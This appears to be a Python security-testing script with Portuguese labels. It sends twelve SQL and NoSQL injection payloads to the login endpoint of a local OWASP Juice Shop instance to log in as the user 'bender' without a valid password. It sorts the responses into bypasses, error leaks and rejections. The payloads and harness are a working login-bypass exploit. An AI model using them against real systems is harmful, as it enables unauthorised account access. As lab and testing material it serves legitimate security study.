#!/usr/bin/env python3
"""
Verificação Defensiva de Controle de Segurança — PTES (SQL Injection Testing / Technical Guidelines)
Caso 3: Login Bender (http://localhost:3000/rest/user/login)
Objetivo: Sondagem ampla em fluxo único contra o endpoint de login visando a conta
bender@juice-sh.op, enviando uma lista variada de entradas estruturalmente inválidas ou
com caracteres especiais, sem classificar por técnica, reportando:
  - Entradas que resultaram em autenticação bem-sucedida como bender@juice-sh.op sem senha válida;
  - Entradas que causaram comportamento anômalo (autenticação em outra conta, erro 500,
    vazamento de stack trace/erro de banco);
  - Entradas com comportamento esperado (rejeição controlada HTTP 401/400).
"""

import base64
import json
import requests

BASE_URL = "http://localhost:3000"
LOGIN_URL = f"{BASE_URL}/rest/user/login"
TARGET_EMAIL = "bender@juice-sh.op"
TIMEOUT = 10

LEAK_MARKERS = [
    "sqlite_error",
    "sequelizedatabaseerror",
    "syntax error",
    "stack",
    "select * from",
    "at ",
    "sql",
]

PTES_PROBES = [
    {"desc": "E-mail alvo com senha vazia", "payload": {"email": "bender@juice-sh.op", "password": ""}},
    {"desc": "Aspas simples após e-mail do Bender", "payload": {"email": "bender@juice-sh.op'", "password": "123"}},
    {"desc": "E-mail do Bender com comentário SQL (--)", "payload": {"email": "bender@juice-sh.op'--", "password": "123"}},
    {"desc": "E-mail do Bender com comentário hash (#)", "payload": {"email": "bender@juice-sh.op'#", "password": "123"}},
    {"desc": "E-mail do Bender com comentário de bloco (/* */)", "payload": {"email": "bender@juice-sh.op'/*", "password": "*/"}},
    {"desc": "E-mail do Bender com conjunção verdadeira (' AND 1=1--)", "payload": {"email": "bender@juice-sh.op' AND 1=1--", "password": "123"}},
    {"desc": "Tautologia genérica (' OR 1=1--)", "payload": {"email": "' OR 1=1--", "password": "123"}},
    {"desc": "Filtro explícito OR email='bender@juice-sh.op'--", "payload": {"email": "' OR email='bender@juice-sh.op'--", "password": "123"}},
    {"desc": "Filtro LIKE '%bender%' com comentário", "payload": {"email": "' OR email LIKE '%bender%'--", "password": "123"}},
    {"desc": "Ponto e vírgula após e-mail do Bender", "payload": {"email": "bender@juice-sh.op';--", "password": "123"}},
    {"desc": "UNION SELECT direcionado ao Bender", "payload": {"email": "' UNION SELECT * FROM Users WHERE email='bender@juice-sh.op'--", "password": "123"}},
    {"desc": "Objeto JSON aninhado no lugar do e-mail do Bender", "payload": {"email": {"$eq": "bender@juice-sh.op"}, "password": "123"}},
]


def get_logged_in_user(resp_json: dict) -> str:
    auth = resp_json.get("authentication", {})
    if auth.get("umail"):
        return auth["umail"]
    token = auth.get("token", "")
    parts = token.split(".")
    if len(parts) >= 2:
        try:
            padded = parts[1] + "=" * (-len(parts[1]) % 4)
            data = json.loads(base64.urlsafe_b64decode(padded).decode("utf-8"))
            return data.get("data", {}).get("email", "desconhecido")
        except Exception:
            pass
    return "desconhecido"


def detect_leaks(text: str) -> list[str]:
    lower = text.lower()
    return [m for m in LEAK_MARKERS if m in lower]


def run_ptes_login_bender():
    print("=" * 80)
    print("SONDAGEM DE VALIDAÇÃO DE ENTRADA — PTES (Caso 3: Login Bender)")
    print(f"Endpoint: {LOGIN_URL} | Conta-alvo: {TARGET_EMAIL}")
    print("=" * 80)

    bender_bypasses = []
    other_anomalies = []
    expected_rejections = []

    for idx, probe in enumerate(PTES_PROBES, start=1):
        desc = probe["desc"]
        payload = probe["payload"]
        try:
            resp = requests.post(LOGIN_URL, json=payload, timeout=TIMEOUT)
            status = resp.status_code
            body = resp.text
        except requests.RequestException as exc:
            other_anomalies.append((idx, desc, payload, f"Exceção HTTP: {exc}"))
            print(f"[{idx:02d}] {desc} -> ANÔMALO (Exceção: {exc})")
            continue

        leaks = detect_leaks(body)

        if status == 200 and "authentication" in body.lower():
            user_email = get_logged_in_user(resp.json())
            if user_email.lower() == TARGET_EMAIL.lower():
                detail = f"HTTP 200 — Autenticação bem-sucedida como {user_email!r} sem senha válida"
                bender_bypasses.append((idx, desc, payload, detail))
                print(f"[{idx:02d}] {desc} | HTTP {status} -> BYPASS BENDER ({detail})")
            else:
                detail = f"HTTP 200 — Bypass autenticou em conta diferente da visada ({user_email!r})"
                other_anomalies.append((idx, desc, payload, detail))
                print(f"[{idx:02d}] {desc} | HTTP {status} -> ANÔMALO ({detail})")
        elif status >= 500 or leaks:
            detail = f"HTTP {status} — Vazamento de erro interno/banco (assinaturas: {leaks})"
            other_anomalies.append((idx, desc, payload, detail))
            print(f"[{idx:02d}] {desc} | HTTP {status} -> ANÔMALO ({detail})")
        elif status in (400, 401, 403, 422):
            expected_rejections.append((idx, desc, payload, f"HTTP {status}"))
            print(f"[{idx:02d}] {desc} | HTTP {status} -> ESPERADO (Rejeição controlada)")
        else:
            detail = f"Status HTTP inesperado: {status}"
            other_anomalies.append((idx, desc, payload, detail))
            print(f"[{idx:02d}] {desc} | HTTP {status} -> ANÔMALO ({detail})")

    print("\n" + "=" * 80)
    print("RESUMO DA SONDAGEM PTES (Login Bender)")
    print("=" * 80)
    print(f"Total de entradas testadas                              : {len(PTES_PROBES)}")
    print(f"Autenticações bem-sucedidas como {TARGET_EMAIL:<20}: {len(bender_bypasses)}")
    print(f"Outros comportamentos anômalos (erro 500 / outra conta) : {len(other_anomalies)}")
    print(f"Comportamento esperado (rejeições controladas 4xx)      : {len(expected_rejections)}")

    if bender_bypasses:
        print(f"\n[1] Entradas que autenticaram como {TARGET_EMAIL} sem senha válida:")
        for idx, desc, payload, detail in bender_bypasses:
            print(f"  - [#{idx:02d}] {desc}: email={payload['email']!r} -> {detail}")

    if other_anomalies:
        print("\n[2] Entradas que causaram outros comportamentos anômalos:")
        for idx, desc, payload, detail in other_anomalies:
            print(f"  - [#{idx:02d}] {desc}: email={payload['email']!r} -> {detail}")
    print("=" * 80)


if __name__ == "__main__":
    run_ptes_login_bender()
